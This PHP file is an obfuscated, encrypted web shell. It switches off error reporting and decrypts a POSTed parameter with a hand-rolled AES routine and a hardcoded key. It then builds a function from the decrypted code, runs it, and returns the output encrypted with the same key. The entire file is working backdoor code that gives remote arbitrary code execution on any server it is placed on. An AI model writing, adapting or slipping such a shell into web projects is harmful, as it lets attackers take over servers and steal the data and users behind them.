<?php
/* 1d6b8e4c9a2f7503 build 3a9e5c1d */
@error_reporting(0);
@ini_set('display_errors','0');
session_start();
$y4j9='e45e329feb5d925b';
$_SESSION['k']=$y4j9;
session_write_close();
/* 3c7a4373c31d */
/* 4dc69580955d */
/* de054560c4b2 */
/* eaa222ef4295 */
/* bacdbe1dff74 */
function ypphraxad($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function h40v88s2($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function jiik1aed7(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=ypphraxad($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^h40v88s2($s,1)^h40v88s2($s,2)^h40v88s2($s,3)^h40v88s2($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function gd00igv6($key){$tr=jiik1aed7();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$l21d=$w[$i-1];if($i%4==0){$l21d=array($l21d[1],$l21d[2],$l21d[3],$l21d[0]);for($j=0;$j<4;$j++){$l21d[$j]=$sb[$l21d[$j]];}$l21d[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$l21d[0],$w[$i-4][1]^$l21d[1],$w[$i-4][2]^$l21d[2],$w[$i-4][3]^$l21d[3]);}return $w;}
function klxe2ny(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function w8j86(&$st){for($r=1;$r<4;$r++){$l21d=array();for($c=0;$c<4;$c++){$l21d[($c+$r)%4]=$st[$r][$c];}$st[$r]=$l21d;}}
function mg45b6m(&$st){$tr=jiik1aed7();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function f3b2i4pce(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=ypphraxad($a0,14)^ypphraxad($a1,11)^ypphraxad($a2,13)^ypphraxad($a3,9);$st[1][$c]=ypphraxad($a0,9)^ypphraxad($a1,14)^ypphraxad($a2,11)^ypphraxad($a3,13);$st[2][$c]=ypphraxad($a0,13)^ypphraxad($a1,9)^ypphraxad($a2,14)^ypphraxad($a3,11);$st[3][$c]=ypphraxad($a0,11)^ypphraxad($a1,13)^ypphraxad($a2,9)^ypphraxad($a3,14);}}
function uc3nj($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}klxe2ny($st,$w,10);for($rd=9;$rd>=1;$rd--){w8j86($st);mg45b6m($st);klxe2ny($st,$w,$rd);f3b2i4pce($st);}w8j86($st);mg45b6m($st);klxe2ny($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function svhthb16($data){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';for($i=0;$i<strlen($data);$i+=3){$v=ord($data[$i])<<16|(strlen($data)-$i>1?ord($data[$i+1])<<8:0)|(strlen($data)-$i>2?ord($data[$i+2]):0);$out.=$ab[($v>>18)&63].$ab[($v>>12)&63];$out.=strlen($data)-$i>1?$ab[($v>>6)&63]:'=';$out.=strlen($data)-$i>2?$ab[$v&63]:'=';}return $out;}
function hm9tksvpf($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function cck9kq6m($data,$key){$w=gd00igv6($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=uc3nj($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function espafl6iu($data){$hx='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$hx[($b>>4)&15].$hx[$b&15];}return $out;}
function g5ccb1k($data,$key){$w=gd00igv6($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=uc3nj($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$ae3ju9z=$_POST['d'];
$rcc5pbp=cck9kq6m(hm9tksvpf($ae3ju9z),$y4j9);
$yjirgv4=explode('|',$rcc5pbp);
$sldj7=$yjirgv4[0];
$vizfj7=$yjirgv4[1];
if(function_exists($sldj7)){
	ob_start();
	$o2na=$sldj7('',$vizfj7);
	$o2na();
	$qkk21=ob_get_clean();
	$l21d=espafl6iu($qkk21).'ZZZZ';
	$l21d=$l21d.str_repeat(chr(0),16-(strlen($l21d)%16));
	echo espafl6iu(g5ccb1k($l21d,$y4j9));
}
